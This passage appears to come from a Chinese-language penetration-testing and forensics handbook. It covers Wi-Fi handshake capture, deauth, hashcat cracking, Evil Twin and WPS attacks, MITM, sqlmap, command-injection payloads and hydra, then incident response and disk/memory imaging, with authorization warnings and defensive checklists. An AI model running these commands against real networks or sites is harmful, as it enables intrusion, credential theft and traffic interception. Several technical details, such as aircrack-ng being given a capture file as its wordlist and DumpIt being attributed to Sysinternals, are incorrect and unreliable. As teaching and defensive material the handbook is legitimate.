   │                                     │
   │──── M3 (MIC + GTK) ─────────────────▶│   阶段3：密钥确认
   │                                     │
   │◀─── M4 (MIC) ──────────────────────│   阶段4：确认
   │                                     │
   ═══════ 数据流（CCMP 加密）══════════════
```

**为什么「M2 就够了」**：M2 里携带 **PMKID**（由 PMK 派生），而 PMK = f(PSK, SSID)。
攻击者拿到 PMKID 后，可在本地对**任意候选口令**计算同样的 PMKID 并比对——
**整个过程不需要再连一次 AP，可以无限次试，速度只受显卡算力限制。**

**这就是 WPA2 的根本脆弱性：它把「验证口令正确与否」的动作暴露在了空中。**

**抓握手的实操**

```bash
# 方式 A：只抓，不打扰（客户端自然重连时才抓到，成功率随时间上升）
sudo airodump-ng --bssid AA:BB:CC:DD:EE:FF --channel 6 -w handshake.pcapng wlan0mon
# 观察右上角 "WPA handshake" 出现即命中，按 Ctrl+C 停止

# 方式 B：主动 deauth 逼客户端重连（成功率更高，但会短暂断网 —— 属于有副作用的攻击）
sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF --ignore-negative-one wlan0mon
#   -0 5        : 发 5 个 deauth 帧
#   -a <BSSID>  : 目标 AP
#   --ignore-negative-one : 忽略「AP 仍在发 beacon」的提示（正常现象）
```

> ⚠️ **deauth 是有副作用的动作**：目标客户端会真的断网重连，用户能感知。
> 在授权测试中这属于**可接受的干扰**，但必须事先在授权书里写明。
> 若目标是「生产网不可中断」的评估，**优先用方式 A**，或选在业务低谷。

**方式 C：PMKID 路线（不需要客户端配合，也不需要 deauth）**

hcxtools 系列（`hcxdumptool` + `hcxpcapngtool`）利用的是：**AP 会在某些主动认证
流程中主动泄露 PMKID**，客户端甚至不需要真的参与握手。这是 WPA2 的另一个实现层缺陷。

```bash
# 抓 PMKID（本机当前缺失，需安装）
sudo apt install -y hcxtools   # 或从源码编译 hcxtools
sudo hcxdumptool -i wlan0mon -w pmkid.pcapng --enable_status=15

# 转换成 hashcat 可吃的格式（.22000）
hcxpcapngtool -r pmkid.pcapng -o pmkid.22000

# 破解
hashcat -m 22000 pmkid.22000 wordlist.txt
```

> **PMKID 的意义不只是「另一种抓法」**：它证明了「认证过程主动泄露密钥材料」是
> 协议设计层面的问题，而非客户端实现问题。防守端只要**正确实现并使用 WPA2/WPA3**，
> 就会自动免疫——因为 AP 不需要主动做认证。

**判断握手是否「完整」（很多人抓了半截却拿去爆破，白跑）**

```bash
# aircrack-ng 会自己判断，输出 "1 potential try" 之类提示
sudo aircrack-ng handshake.pcapng

# 用 tshark 数一下 EAPOL 帧和 MIC 情况
tshark -r handshake.pcapng -Y eapol -T fields -e eapol.type | sort | uniq -c
#   期望看到 type 1,2,3,4 各至少一次
#   常见残缺：只有 type 1,2（缺 M3/M4）—— 这种情况 aircrack-ng 仍可能算出，
#   但 hashcat 的 -m 25000 对残缺握手支持更好

# 提取握手转成 hashcat 格式
hcxpcapngtool -r handshake.pcapng -o handshake.22000
```

#### 7.1.4 离线爆破：命令、模式号与真实成本

**两种主流爆破器**

```bash
# A. aircrack-ng（CPU，单机，字典小）
sudo aircrack-ng -w handshake.pcapng -b AA:BB:CC:DD:EE:FF wordlist.txt

# B. hashcat（GPU，支持掩码与规则，效率高一个量级以上）
#    模式号必须背下来：
#      2500  = WPA/WPA2 握手（PMKID+EAPOL 合并格式用 22000）
#      22000 = WPA-PMKID+EAPOL 合并（新格式，优先用这个）
#      22001 = WPA-PMKID-ID（PMKID 专用）
#      22911 = EAPOL 专用
hashcat -m 22000 handshake.22000 rockyou.txt

# C. John the Ripper（备选）
john --format=wpapcap handshake.22000
john --format=wpapcap handshake.22000 --wordlist=rockyou.txt
```

**掩码攻击（比纯字典高效得多）**

```bash
# 8 位数字生日型：?d 表示单个数字，8 个 = 8 位
hashcat -m 22000 handshake.22000 -a 3 '?d?d?d?d?d?d?d?d' --potfile-disable

# 常见弱口令模式：日期、姓名拼音、手机号后 8 位
hashcat -m 22000 handshake.22000 -a 3 '?d?d?d?d?d?d?d?d?d?d?d'   # 11 位手机号
hashcat -m 22000 handshake.22000 -a 3 '?l?l?l?l?l?l?l?l'          # 8 位小写字母

# 字典 + 规则（最佳性价比）
hashcat -m 22000 handshake.22000 -r rules/best64.rule rockyou.txt

# 纯 CPU 暴力（无 GPU 时，aircrack-ng 支持）
sudo aircrack-ng -w handshake.pcapng -b <BSSID> -a 3 wordlist.txt
```

**真实成本参考（让哥哥对「难不难」有直觉）**

| 口令强度 | 破解可行性 |
|---|---|
| `12345678` / `password` / `admin` | 毫秒级，任何字典秒破 |
| 8 位纯数字 | 主流 GPU 约 **几分钟到几小时**（取决于算力） |
| 8 位小写字母 | 数小时到数天 |
| 8 位大小写+数字 | 数天到数月 |
| 12 位随机混合 | 现实不可破 |
| **WPA3 (SAE)** | **离线爆破路线彻底失效**（见 7.1.6） |

> ⚠️ **hashcat 与本机 ARM**：本机 `hashcat` 缺失，且 ARM 上 hashcat 的 GPU 支持
> （尤其是 Apple Silicon 的 Metal 后端）远不如 x86+CUDA 成熟。
> **推荐路线**：物理 x86 机器 + NVIDIA/AMD 显卡跑 hashcat；
> 本机 ARM 只做「抓包 + 验证」这类 CPU 侧工作，或用 `aircrack-ng` 跑小字典。

#### 7.1.5 注入、关联攻击与 Rogue AP

这一类是「让设备连接到我控制的假 AP」或「利用客户端的自动连接行为」。

**aireplay-ng 常用模式**

```bash
# 0: deauth（强制断连）—— 已在 7.1.3 讲
sudo aireplay-ng -0 5 -a <BSSID> --ignore-negative-one wlan0mon

# 1: 伪 AP 发起关联（让客户端相信是合法 AP）
sudo aireplay-ng -1 0 -a <BSSID> -e <ESSID> wlan0mon

# 2: 交互式数据包注入（手工挑选并重放数据帧）
sudo aireplay-ng -2 -b <BSSID> -k 1 wlan0mon

# 3: ARP 回放（WEP 专用）
sudo aireplay-ng -3 -b <BSSID> -h <SRC_MAC> wlan0mon

# 5: 保持连接（配合 -2 保持客户端在线）
sudo aireplay-ng -5 0 -a <BSSID> -b <BSSID> wlan0mon

# 6: 只发数据帧（纯流量注入）
sudo aireplay-ng -6 -b <BSSID> wlan0mon

# 9: 测试注入能力（先测这个再动手）
sudo aireplay-ng --test wlan0mon
```

**Rogue AP / Evil Twin（假热点）**

Rogue AP 的危险不在于「抢到密码」，而在于**让用户的流量主动流经你的设备**。

```bash
# 方式 A：hostapd（最通用，本机当前缺失）
sudo apt install -y hostapd
cat > /tmp/hostapd.conf <<'EOF'
interface=wlan0mon
driver=nl80211
ssid=FreeCoffeeShop
hw_mode=g
channel=6
ieee80211n=1
auth_algs=1
wpa=0
EOF
sudo hostapd /tmp/hostapd.conf

# 方式 B：airbase-ng（本机已有 /usr/sbin/airbase-ng）
sudo airbase-ng -e FreeCoffeeShop -c 6 -a 11:22:33:44:55:66 wlan0mon
#   -e : 伪造的 SSID（与真实 AP 同名 = Evil Twin）
#   -c : 信道
#   -a : 伪造 BSSID

# 方式 C：bettercap（一体化，可同时做 ARP/DNS 欺骗，本机缺失）
sudo apt install -y bettercap
sudo bettercap -eval
sudo bettercap -net.arp.spoof on -net.arp.spoof.target <VICTIM_IP>
```

> **airbase-ng 的硬限制**：它需要网卡同时支持 **managed + monitor** 模式切换，
> 很多 USB 网卡做不到（只能 monitor 或只能 managed）。**若 airbase-ng 报错，
> 换 hostapd**，hostapd 用 `nl80211` 驱动路径兼容性更好。

> ⚠️ **Evil Twin 的法律性质**：架设假热点诱骗他人接入属于**诈骗/侵犯通信秘密**的范畴，
> 在多数国家/地区均属违法，且**几乎不存在合法的授权场景**（除非是明确授权的
> 企业内部钓鱼演练，且需单独书面许可 + 提前告知员工）。
> **本手册列出它，是为了让你能识别和防守，不是为了让你去架。**

**关联攻击（Karma 类）**

原理：很多无线客户端在扫描时**主动广播 Probe Request，询问「有没有叫 X 的热点」**，
且不验证对方是否为真正的同名 AP。攻击者伪造任意常见 SSID 的响应，即可诱骗客户端关联。

```bash
# 前提：客户端连接到了你伪造的开放 AP
sudo airbase-ng -e "Starbucks" -c 6 wlan0mon
# 配合 mitmproxy/bettercap 做后续流量劫持

# 防守侧对应（必须知道才能防）：
#   - 客户端不发送「主动探测任意 SSID」的 Probe Request（现代系统默认关闭）
#   - 随机化 MAC 地址（但注意：随机 MAC 反而帮了 Karma，因为会探测大量 SSID）
#   - 802.11r/802.11w（FT + 管理帧保护）可显著缓解
```

**WPS 攻击（PIN 暴力）**

```bash
# reaver（apt 可装，本机缺失）
sudo apt install -y reaver
sudo reaver -i wlan0mon -b <BSSID> -vv

# Pixie Dust：无需暴力，利用 WPS 实现中的随机数缺陷，数十秒出结果
# （成功率因设备实现而异）
```

> **WPS 是被反复证明的设计缺陷**：2011 年（Brute Force vs. Pixie Dust）、
> 后续多次实现级漏洞，让 WPS 从「便利功能」变成「永久弱点」。
> **防守第一动作：关闭 WPS**。这一条值得写进任何无线加固清单的第一行。

#### 7.1.6 WPA3 如何让「离线爆破」彻底失效（本章最有价值的部分）

**SAE 的核心变化**

| | WPA2-PSK | WPA3-SAE |
|---|---|---|
| 密钥派生 | 直接 `PMK = PBKDF2(PSK, SSID)` | `PMK = f(PMK, 双方随机数, MAC, SSID, ...)` |
| 握手是否泄露等价物 | ✅ 泄露 PMKID | ❌ **不泄露任何可离线验证量** |
| 离线字典攻击 | ✅ 可行 | ❌ **不可行** |
| 攻击者能否伪装成 AP | ✅ 容易（除非有证书 pinning） | ✅ 仍可以（除非用证书固定） |
| 抗 deauth | ❌ 无保护 | ✅ 需 802.11w/PMF |
| 每设备独立密钥 | ❌ 共享 PSK | ✅ 支持（配对后各自独立） |

**SAE 为什么抗离线爆破**：SAE 用的是 **Dragonblood** 修正过的密码认证密钥交换，
其数学构造使得**任何旁观者拿到的信息都无法用于离线验证候选密码**。
每个会话用全新的随机数，攻击者每次尝试都必须重新参与一次完整交互 → 速度被网络往返限制，
而不是被 GPU 算力限制。**这才是真正的「抗暴力」设计。**

**但 WPA3 有两个必须知道的缺口**

1. **过渡模式（Transition Mode）降级**：AP 同时广播 WPA2 和 WPA3 时，攻击者可诱导客户端
   降级到 WPA2 → 破解 WPA2 即可。**因此「WPA3 开了就安全」是错的 —— 要确认没有 WPA2 回落。**
2. **WPA3-Evil-Twin（2020 年披露）**：对某些过渡模式 AP，即使客户端选了 WPA3，
   攻击者仍可通过伪造同 SSID 的 WPA3 AP 诱骗连接（利用客户端「自动加入已知网络」的倾向）。

**无线加固清单（按性价比排序，防守方直接用）**

| 优先级 | 措施 | 阻断了什么 |
|---|---|---|
| **P0** | **关闭 WPS**（PIN/推送按钮） | Pixie Dust / PIN 暴力 |
| **P0** | 全面 **WPA3-SAE + PMF(802.11w) 强制**，关闭 WPA2 回落 | 离线爆破、降级、deauth |
| **P0** | 口令 ≥ 12 位随机，**不要用生日/姓名/手机号** | 掩码与字典攻击 |
| P1 | 每设备独立密钥（WPA3 支持）或独立 SSID+强口令 | 一台泄露拖垮全网 |
| P1 | 隐藏 SSID（仅减少可见性，**不是安全措施**） | 仅降低被动发现，不防定向攻击 |
| P1 | 关闭 802.11r 之外的过期协议；确认未启用 WEP/TKIP | 老协议降级 |
| P2 | 关闭 WPS + 改掉默认管理密码 + 关闭远程管理 | 管理面沦陷 |
| P2 | 定期用被动扫描做信道规划（2.4G 只用 1/6/11） | 性能与稳定性（间接安全收益） |
| P2 | 监控 Deauth/Disassoc 帧比例（Kismet/无线 IDS） | 主动攻击发现 |

> **防守视角的一句话总结**：无线安全的重心**不在「密码够不够长」，而在「协议对不对」**。
> WPA3 + PMF + 关 WPS 三件事做完，「破解 Wi-Fi」这条路在技术层面基本就封死了；
> 口令强度只是最后一道兜底。

#### 7.1.7 蓝牙、NFC、RFID：物理层的另外三扇门

这些常被忽略，但它们比破解 Wi-Fi 更容易得手。

**蓝牙（BLE 尤其危险）**

```bash
# 基础信息收集
bluetoothctl list
bluetoothctl show
bluetoothctl info <MAC>
bluetoothctl scan on

# BLE 广播嗅探（手机/手表/门锁/ beacon 都在广播里泄露信息）
sudo apt install -y bettercap
sudo bettercap -eval "net.recon.on"
sudo bettercap -eval "net.recon.title \"BLE Sniff\""
sudo bettercap -eval "net.recon.set.active true"

# 经典蓝牙嗅探需要专用硬件（Ubertooth One）
```

> **BLE 广播泄露的典型信息**：设备的**稳定设备标识符**（MAC / iBeacon UUID）、
> 连接的**物理地址**（不是 IP）、以及部分设备的**位置与活动规律**。
> 防守措施：关闭不需要的 BLE 广播、每次广播使用**随机化地址**、限制 beacon 权限。

**NFC**

```bash
sudo apt install -y nfc-tools
nfc-list -v                                  # 探测 NFC 设备
nfc-mfultag -r                               # MIFARE Classic 读写（需卡片在旁）
nfc-list -e                                  # 枚举环境中的 NFC 目标
```

> **NFC 的现实风险**：公交卡、门禁卡、工牌在靠近时可被读取；部分老卡可被克隆。
> 防守：门禁改用 **DESFire EV2/3 + 动态验证码**（防克隆），
> 敏感工牌使用**屏蔽卡套**（物理屏蔽，几十块钱，极其有效）。

**RFID**

```bash
# proxmark3（本机缺失，需专用硬件：Proxmark3 Easy 或 Chameleon）
sudo apt install -y proxmark3
proxmark3 /dev/ttyUSB0
#   hf search       扫描高频 RFID
#   hf mf autopwn   尝试破解 MIFARE Classic（已知经典漏洞）
```

> **RFID 卡克隆是门禁体系的常见破口**：125kHz ID 卡（EM4100）几乎可秒克隆，
> MIFARE Classic 有已公开的密钥恢复方法。
> **防守关键动作：门禁系统改用 13.56MHz 加密卡 + 后台权限校验，不能只信卡号。**

#### 7.1.8 无线攻防的完整实操流程（授权靶场 SOP）

```bash
# ── 阶段 0：合规确认（书面授权书在手再开始，没有就停）
#    确认：资产标识、时间窗口、允许手段、禁止项、应急联系人

# ── 阶段 1：环境准备（物理机 + AR9271/8812AU）
sudo airmon-ng check
sudo airmon-ng start wlan0
iw dev | grep -A3 "Interface wlan0mon"

# ── 阶段 2：被动侦察
sudo airodump-ng --write recon.pcapng wlan0mon
# 记录：目标 BSSID / 信道 / 加密套件 / 信号强度

# ── 阶段 3：捕获握手（先试被动，再考虑 deauth）
sudo airodump-ng --bssid <BSSID> --channel <CH> -w handshake.pcapng wlan0mon
# 若 2 分钟内无握手，且授权书允许干扰：
sudo aireplay-ng -0 5 -a <BSSID> --ignore-negative-one wlan0mon

# ── 阶段 4：转换格式 + 验证完整性
hcxpcapngtool -r handshake.pcapng -o handshake.22000
tshark -r handshake.pcapng -Y eapol -T fields -e eapol.type | sort | uniq -c

# ── 阶段 5：离线爆破（优先 hashcat on GPU 机器）
hashcat -m 22000 handshake.22000 rockyou.txt
hashcat -m 22000 handshake.22000 -a 3 '?d?d?d?d?d?d?d?d'

# ── 阶段 6：验证成功并留证
#   成功后立刻记录：握手包哈希、破解耗时、口令来源、时间戳
#   ⚠️ 破解成功 = 授权范围内的既定目标达成，不要扩大战果

# ── 阶段 7：收尾
sudo airmon-ng stop wlan0mon
#   恢复网卡原状态，清理临时文件（handshake.pcapng 含敏感信息）
```

**每一阶段都对应一个防守检测点**

| 攻击阶段 | 防守方能看到的信号 |
|---|---|
| 被动侦察 | 无线 IDS 记录 Beacon 监听密度异常；客户端侧无感知 |
| 捕获握手 | 流量工程（WIDS）出现 Deauth 帧激增 |
| 强制 deauth | **客户端断网重连**（用户可感知）、Deauth 帧数量异常 |
| 爆破 | 无（离线，不产生任何无线流量 ★ 这是最难检测的一步） |
| Rogue AP | 终端关联到**陌生 BSSID**（EDR/WIDS 可查）、出现同名多 BSSID |
| MITM | 证书链异常、企业 CA 未被信任、SSL 错误提示 |

> ★ **关键洞见**：**离线爆破阶段在无线侧完全不可见**。
> 所以无线防护的重心必须前置到「**让离线爆破这条路根本不存在**」——
> 即 WPA3 + 强口令 + 关闭 WPS。**事后再怎么检测都是马后炮。**

#### 7.1.9 本节工具可用性（本机实测，2026-12-02）

| 工具 | 本机状态 | 用途 |
|---|---|---|
| `airmon-ng` | ✅ `/usr/sbin/airmon-ng` | 监听模式管理 |
| `airodump-ng` | ✅ `/usr/sbin/airodump-ng` | 侦察 + 抓握手 |
| `aircrack-ng` | ✅ `/usr/bin/aircrack-ng` | 离线爆破 |
| `aireplay-ng` | ✅ `/usr/sbin/aireplay-ng` | 注入 / deauth |
| `airbase-ng` | ✅ `/usr/sbin/airbase-ng` | Rogue AP |
| `wifite` | ✅ `/usr/sbin/wifite` | 自动化串起来 |
| `iw` | ✅ `/usr/sbin/iw` | 无线接口管理（`iw list` 空 → 无 PHY） |
| `wpa_supplicant` | ✅ `/usr/sbin/wpa_supplicant` | 连接管理 |
| `tshark` | ✅ 4.2.5 | 帧解码 / 过滤 |
| `scapy` | ✅ 2.5.0 | 原始帧构造 |
| `bettercap` | ❌ 可装（`2.41.5-0kali1`） | BLE 嗅探 / ARP-DNS 欺骗 |
| `hostapd` | ❌ 可装（`2:2.11-7`） | Rogue AP |
| `reaver` | ❌ 可装（`1.6.6-2+b3`） | WPS PIN 攻击 |
| `hcxtools` | ❌ 需源码编译 | PMKID 抓取 |
| `hashcat` | ❌ ARM 支持差，建议用 x86 机器 | GPU 爆破 |
| `proxmark3` | ❌ 需专用硬件 | RFID 克隆 |

**硬件结论（复述强调）**：本机 `iw list` 空、无 wlan 接口、
`lsmod` 仅有 `cfg80211` 框架模块 → **本节所有无线攻击性命令在 Parallels 虚拟机内无法执行**。
需在**物理机 + AR9271/8812AU** 上操作。本机在无线体系中只能承担**日志分析、帧解码、报告撰写**角色。

### 7.2 抓包与流量分析

```bash
# 基础抓包
sudo tcpdump -i eth0 -nn -A 'port 80'
tshark -i eth0 -Y "http.request" -T fields -e http.host -e http.request.uri
sudo tshark -r capture.pcapng -Y 'dns' -T fields -e dns.qry.name

# 协议解码统计（先看整体，再看细节）
tshark -r capture.pcapng -q -z io,phs
tshark -r capture.pcapng -q -z conv,tcp

# 提取文件（从 pcap 里捞出上传的文件）
tshark -r capture.pcapng --export-objects http,extracted/

# 无线抓包分析
tshark -r cap.pcapng -Y "wlan.fc.type_subtype==0x8" -T fields -e wlan.ssid
```

**防守对应**
- 核心网段（服务器区）**必须镜像口抓包**（SPAN/TAP），只抓边界不够
- 长期保存流量元数据（全量存储成本高，可用 NetFlow/sFlow 补足）
- 关键：**看到加密流量不等于安全** —— TLS 内的横向移动、隧道都藏在里面

### 7.3 中间人（MITM）

```bash
# bettercap：ARP/DNS 欺骗一体
sudo bettercap -eval
sudo bettercap -eval "net.reveal"
sudo bettercap -A
sudo bettercap -net.arp.spoof on -net.arp.spoof.target <VICTIM>

# ettercap（图形/文本）
sudo ettercap -G -i eth0 -T arp -s <SRC> -t <DST> -F filter.txt
sudo ettercap -F filter.txt -X sslstrip -i eth0

# mitmproxy（Web 应用测试最佳）
mitmproxy --mode transparent --showhost
mitmdump -w out.flow -p 8080

# SSL 解密的三个前提（防守方要一个个堵）
#   1. 用户/终端不信任企业 CA（EDR 通常能发现）
#   2. 应用不做证书固定（pinning）
#   3. 有明文 HTTP 可用（sslstrip 降级）
```

**防守对应**
- **强制 HTTPS + HSTS**（含 `includeSubDomains`、`preload`）
- 客户端全量安装企业根证书 → 任何 MITM CA 都不被信任
- **证书固定**（移动端、API 客户端）—— 这是防 MITM 最硬的一招
- 关闭明文 HTTP 端口（80 只做 301 跳转）
- EDR 侧监控 `SSLKEYLOGFILE` 环境变量与异常 CA 签发

---

## 八、攻防技巧：Web 与数据库

### 8.1 SQL 注入

```bash
# sqlmap：先低风险探测
sqlmap -u "https://target/page?id=1" --batch --level=1 --risk=1
# 确认存在后再按需提权/导出（务必带 --dbs，限定范围）
sqlmap -u "https://target/page?id=1" --batch --dbs --level=3 --risk=2
# 抓取后台入口
sqlmap -u "https://target/page?id=1" --batch --crawl=3
# 读本地文件（需 FILE 权限 + 目标 OS 猜对）
sqlmap -u "https://target/page?id=1" --batch --file-read=/etc/passwd
```

**防守对应**
- **参数化查询（预编译）** 是唯一根治手段，不是黑名单过滤
- ORM 拼接字符串同样是漏洞（很多团队误以为「用了 ORM 就安全」）
- 最小权限原则：应用账号**不要** `FILE` 权限，不要 `root@localhost`
- WAF 是缓解不是修复

### 8.2 命令注入与文件上传

```bash
# commix（自动化命令注入）
commix -u "https://target/page?cmd=test" --batch

# 手工验证 payload 序列
'; id #        → 基础
'; | id #      → 管道
'; $(id) #     → 命令替换
'; `id` #      → 反引号
```

**防守对应**
- 绝不用字符串拼接调用 shell → 用 `execve` + 参数数组
- 上传目录禁用执行权限（`noexec` 挂载）
- 上传校验：类型、尺寸、内容，且**重命名**（不保留原名）

### 8.3 认证与会话

```bash
# JWT 分析
python3 jwt_tool.py <JWT> -S -p wordlist
hashcat -m 16500 jwt.txt wordlist.txt

# 弱口令/默认口令检测
hydra -L users.txt -P pass.txt -t 4 -s 5 <TARGET> http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"
```

**防守对应**
- Cookie 加 `Secure` / `HttpOnly` / `SameSite`
- 登录失败速率限制 + 账号锁定 + MFA
- 会话 ID 密码学随机、登录后**重新签发**（防会话固定）

---

## 九、攻防技巧：取证、应急与逆向

### 9.1 应急响应：被入侵后的自查顺序

```bash
# 1. 进程：找出伪装成正常服务的进程
ps aux --sort=-%cpu | head -20
ps -ef | grep -v grep | grep -E '^\S+ +[0-9]+' | awk '{print $8}' | sort | uniq -c | sort -rn
ls -l /proc/*/exe 2>/dev/null | grep deleted      # 已删除但仍运行的二进制 ← 强信号

# 2. 网络：谁在往外连
ss -tulpn
cat /etc/hosts
lsof -i -n -P | grep ESTAB

# 3. 持久化：开机自启
systemctl list-unit-files --state=enabled
ls -la /etc/systemd/system/ /etc/cron.d/ /etc/rc.local /etc/init.d/
cat /etc/rc.local

# 4. 账号：有没有多出来的账号 / 被提权的
cat /etc/passwd | awk -F: '$3==0 {print "ROOT: "$1}'
cat /etc/passwd | awk -F: '$7 !~ /(nologin|false)$/ {print $1}'
last -20; lastb -20 | head
grep -E ":0:|:1[0-9]{3}:" /etc/shadow | wc -l

# 5. 日志：找出入侵时间点
journalctl --since "2026-11-01" | grep -iE "sudo|su |accepted|failed"
grep -i "authentication failure" /var/log/auth.log | tail -50
ausearch -m USER_AUTH --start recent

# 6. 文件：近期改动的文件
find / -mtime -7 -type f -not -path "*/proc/*" -not -path "*/sys/*" 2>/dev/null | head -100

# 7. Web 日志
grep -iE "\.\./|\%00|union|select|cmd=|<script" /var/log/apache2/access.log | head -50
```

### 9.2 取证方法论：从「工具清单」到「证据链」

> **本节定位**：前面的 9.1 是**活体系统的应急自查**（人在、系统还跑着、要立刻止损）；
> 本节是**离线证据的严格分析**（系统已关机、要还原「到底发生了什么」）。
> 两者目标不同、节奏不同、留痕要求也不同，**不能混用方法**。
>
> **法律前提**：磁盘/内存取证属于**授权范围内的自有资产或委托取证**。
> 未经授权对他人设备做镜像，性质等同非法搜查。涉刑案件须由有资质人员按
> 当地《电子数据取证》规范操作，并保证**原始镜像只读、哈希可复现、过程可追溯**。

#### 9.2.1 取证的第一性原则

**核心矛盾**：分析会**破坏证据**。每一次写入都会污染现场，每一次「顺手修一下」
都可能让结论失去法律效力。所以取证的纪律是——

| 原则 | 含义 | 落地动作 |
|---|---|---|
| **原始镜像不可变** | 永远不碰原始介质 | 采集后立刻 `chmod 0444` / 挂载为只读 |
| **一切操作留痕** | 每个命令、每个时间戳都可复核 | 开 shell 日志、记 `date`、记操作者 |
| **哈希可复现** | 任何结论都能回到原始数据 | 采集时算 SHA-256，中途再算一次，**一致才继续** |
| **只读挂载** | 绝不以写方式挂载证据盘 | `mount -o ro,noexec,nodev,nosuid` |
| **工作副本分离** | 分析在副本上做，不在原始介质上 | 原始镜像 → 哈希校验 → 复制副本 → 分析副本 |

**标准工作流（五阶段）**

```
① 识别与保全  →  ② 采集（制作镜像）  →  ③ 校验与登记
      ↓
④ 分析（文件系统 / 时间线 / 内存 / 流量）  →  ⑤ 报告与结论
```

**每一阶段都必须产出可交付的记录**，这是取证报告的证据基础。

#### 9.2.2 阶段一：现场保全（活体，最易被破坏的阶段）

**第一步：先别碰系统**

```bash
# 记录当前时间（时区、UTC 都要记，跨时区事件排序全靠它）
date
date -u

# 记录系统身份与运行状态
hostnamectl
uptime
who -a

# 记录已登录用户与登录时间
last -20
lastb -20 | head        # 失败登录（暴力破解线索）

# 记录网络连接与监听端口
ss -tulpn
ip addr show
ip route show

# 记录关键进程
ps aux --sort=-%mem | head -30
ps -ef --forest | head -50

# 记录已加载的内核模块（rootkit 线索）
lsmod
cat /proc/modules

# 记录启动项（持久化线索）
systemctl list-unit-files --state=enabled
ls -la /etc/systemd/system/ /etc/cron.d/ /etc/cron.daily/ /etc/rc.local
crontab -l; for u in $(cut -d: -f1 /etc/passwd); do crontab -l -u $u 2>/dev/null; done

# 记录内核与安全模块状态
uname -a
cat /proc/version
dmesg | tail -50           # 段错误、OOM、内核告警
```

> ⚠️ **取证 vs 应急的顺序冲突**：活体取证要求「**先记录、后采集、绝关机**」，
> 而应急响应要求「**先隔离、后分析**」。二者不可兼得。
> **实操判断**：发现仍在运行的恶意进程且有外联 → **先断网（拔网线/禁用接口），
> 不要先 kill**。杀进程会销毁内存里的关键证据（进程句柄、注入代码、密钥）。
> 正确姿势：**断网保活 → 内存镜像 → 再关机 → 再磁盘分析**。

**第二步：断开网络（保留内存与网络证据）**

```bash
# ⚠️ 优先用「断网但不杀进程」的方式
sudo ip link set eth0 down          # 断网，进程仍在，内存证据完整
# 保留 MAC/ARP 缓存与路由表供后续分析，先别清

# 如果必须阻断但保留证据，先抓一份内存再断
```

#### 9.2.3 阶段二：内存采集（活体证据，最易失真）

内存是最脆弱的证据：**一断电、一重启，全没了**。所以先做内存，再做磁盘。

**Linux 内存采集**

```bash
# 方法 A：/proc/kcore（需 root，最原始）
sudo dd if=/proc/kcore of=/mnt/evidence/mem.raw bs=1M status=progress

# 方法 B：LiME 内核模块（推荐，能采到物理内存且更完整）
sudo insmod lime.ko "path=/mnt/evidence/mem.lime format=lime"
sudo cat /mnt/evidence/mem.lime > /mnt/evidence/mem.raw
sudo rmmod lime

# 方法 C：AVML（静态编译，无需装模块，ARM 友好）
sudo ./avml mem.lime
```

**Windows 内存采集**

```bash
# DumpIt（微软官��� Sysinternals）
DumpIt.exe /O mem.dmp

# Magnet RAM Capture（免费，界面友好，输出 AFF4）
# 或用 WinPmem
```

> ⚠️ **ARM 架构注意**：本机为 `aarch64`。LiME 需要**为当前内核版本编译**，
> 预编译模块通常不通用。AVML 因静态编译、跨架构，更适合 ARM。
> 内存镜像体积 ≈ 物理内存大小，**采集前务必确认磁盘剩余空间**。

```bash
df -h /mnt/evidence
free -h
```

**内存镜像的哈希必须立即记录**（采集过程本身会轻微扰动内存，这是已知的取证局限，
报告中应如实说明）：

```bash
sha256sum /mnt/evidence/mem.raw | tee /mnt/evidence/SHA256SUMS
```

#### 9.2.4 阶段三：磁盘镜像制作（标准取证动作）

**原则**：**永远不直接在原盘上分析**。先做一份位级镜像（bit-for-bit）。

```bash
# 识别设备
lsblk -f
sudo fdisk -l
sudo sfdisk -l /dev/sdX

# 记录磁盘序列号（全球唯一，用于证明是同一块盘）
sudo hdparm -I /dev/sdX | grep -i serial

# ── 方式 A：普通 dd（简单，占空间）
sudo dd if=/dev/sdX of=/mnt/evidence/disk.img bs=4M status=progress conv=sync,noerror
#   conv=noerror ：跳过坏道（否则遇坏道就停）
#   conv=sync   ：保证每块写完（断电不易损坏镜像）

# ── 方式 B：dc / dcfldd（断点续传 + 自动跳过坏块，本机缺失）
sudo apt install -y dc dcfldd
sudo dcfldd if=/dev/sdX of=/mnt/evidence/disk.img bs=4M
#   中断后重跑同一命令会自动续传，这是它的核心价值

# ── 方式 C：EWF 格式（取证标准格式，支持压缩+分段+元数据，本机缺失）
sudo apt install -y ewf-tools
sudo ewfacquire -t /mnt/evidence/ -f disk.e01 /dev/sdX
#   EWF 的意义：格式自带 case 号、采集人、时间戳、哈希 —— 法庭上更易被采信

# 校验
sha256sum /mnt/evidence/disk.img | tee -a /mnt/evidence/SHA256SUMS
```

> **为什么推荐 EWF**：`.e01` 内嵌了完整的**证据保管链（chain of custody）元数据**。
> 司法场景下，「原始镜像 + 独立哈希文件」可被质疑链不完整，而 EWF 自带元数据。
> `ewfmount` 可把 EWF 挂载成普通块设备，后续所有 TSK 工具照常使用。

**同时采集易失数据（易失性排序）**

```bash
# 运行中的进程与网络连接
sudo ss -tulpn > /mnt/evidence/netstat.txt
sudo netstat -antp > /mnt/evidence/netstat2.txt
sudo lsof -nP > /mnt/evidence/lsof.txt
ps auxwwf > /mnt/evidence/ps.txt

# 环境变量（常藏凭据）
sudo sh -c 'env; cat /proc/*/environ 2>/dev/null' > /mnt/evidence/env.txt

# 路由与 ARP
ip route show > /mnt/evidence/route.txt
ip neigh show > /mnt/evidence/arp.txt

# 已删除但仍被打开的文件（rootkit 藏身处）
sudo ls -l /proc/*/exe 2>/dev/null | grep deleted > /mnt/evidence/deleted_exe.txt

# 加密卷状态
sudo blkid
cat /proc/mounts | grep -E "crypt|LUKS"

# 容器 / 虚拟机痕迹
sudo docker ps -a > /mnt/evidence/docker.txt 2>/dev/null
```

#### 9.2.5 阶段四：文件系统分析（Sleuth Kit 实战）

本机 Sleuth Kit **4.12.1 已装**（`mmls` / `fls` / `icat` / `fsstat` 实测可用）。

**第一步：读分区表**

```bash
mmls disk.img
# 输出示例：
#       Start      End  Sectors  Size Type
#          0     2047     2048   1M   Microsoft reserved
#       2048  1050623  1048576  512M  Linux filesystem
#    1050624  2099199  1048576  512M  Linux filesystem
#
# 关键：Type 列告诉你文件系统类型；"Start" 列是**字节偏移**，后续所有命令都要用

mmls -t gpt -i disk.img     # 指定 GPT/其他分区表类型
```

**第二步：文件系统元数据**

```bash
# 查看目标分区文件系统详情
fsstat -o 2048 disk.img

